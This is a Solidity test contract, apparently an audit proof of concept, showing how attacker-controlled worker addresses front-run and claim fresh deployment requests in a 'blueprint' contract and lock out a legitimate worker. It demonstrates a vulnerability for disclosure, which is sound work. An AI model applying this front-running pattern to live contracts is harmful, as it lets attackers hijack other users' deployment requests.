// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address legitWorker = address(0xCAFE);

        // Baseline: a fresh deployment request can be claimed by a legitimate worker.
        bytes32 pid1 = bytes32(uint256(1));
        vm.prank(victim);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal1", "server1");

        bytes memory claim1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.prank(legitWorker);
        bool okBefore = _probe("legitWorkerClaimsFreshRequest", address(blueprint), claim1);
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Attack: a Sybil swarm of distinct worker EOAs claims fresh requests.
        bytes32 pid2 = bytes32(uint256(2));
        vm.prank(victim);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "server2");
        vm.prank(address(0xA11CE));
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes32 pid3 = bytes32(uint256(3));
        vm.prank(victim);
        bytes32 req3 = blueprint.createProjectIDAndDeploymentRequest(pid3, "proposal3", "server3");
        vm.prank(address(0xB0B));
        blueprint.submitDeploymentRequest(pid3, req3);

        // Post-attack: the legitimate worker cannot claim the fresh request now bound to an attacker worker.
        bytes memory claim2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.prank(legitWorker);
        bool okAfter = _probe("legitWorkerClaimsFreshRequest", address(blueprint), claim2);
        assertFalse(okAfter, "legitimate worker still able to claim after attacker");
    }
}
